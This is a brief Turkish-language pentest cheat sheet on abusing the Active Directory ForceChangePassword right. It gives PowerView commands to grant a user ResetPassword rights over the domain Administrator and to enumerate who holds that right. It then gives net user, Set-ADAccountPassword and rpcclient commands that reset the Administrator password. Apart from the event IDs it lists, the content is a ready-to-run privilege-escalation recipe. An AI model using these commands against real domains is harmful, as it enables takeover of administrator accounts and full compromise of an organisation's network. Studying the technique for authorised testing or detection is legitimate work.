
# ForceChangePassword
```
GUID: 00299570-246d-11d0-a768-00aa006e0529
Event IDs 4723, 4724
```

#### ForceChangePassword ExtendedRight Ekleme
```powershell
Add-DomainObjectAcl -TargetIdentity Administrator -PrincipalIdentity jkimmich -Rights ResetPassword
```

#### Tüm Kullanıcılar
```powershell
Get-DomainObjectAcl | Where-Object {$_.ObjectAceType -match "00299570-246d-11d0-a768-00aa006e0529"} | Select SecurityIdentifier,ObjectAceType | Out-GridView
```

#### Belirli Bir Kullanıcı
```powershell
Get-DomainObjectAcl  -Identity Administrator | Where-Object {$_.ObjectAceType -match "00299570-246d-11d0-a768-00aa006e0529"} | Select SecurityIdentifier,ObjectAceType | Out-GridView
```

#### Parola Değiştirme
```powershell
net user Administrator YeniSifre123! /domain
Set-ADAccountPassword -Identity "Administrator" -NewPassword (ConvertTo-SecureString "NewPassword123!" -AsPlainText -Force) -Reset
```

#### RPC ile Parola Değiştirme
```bash
rpcclient $> setuserinfo2 Administrator 24 'NewPassword123!'
```
---
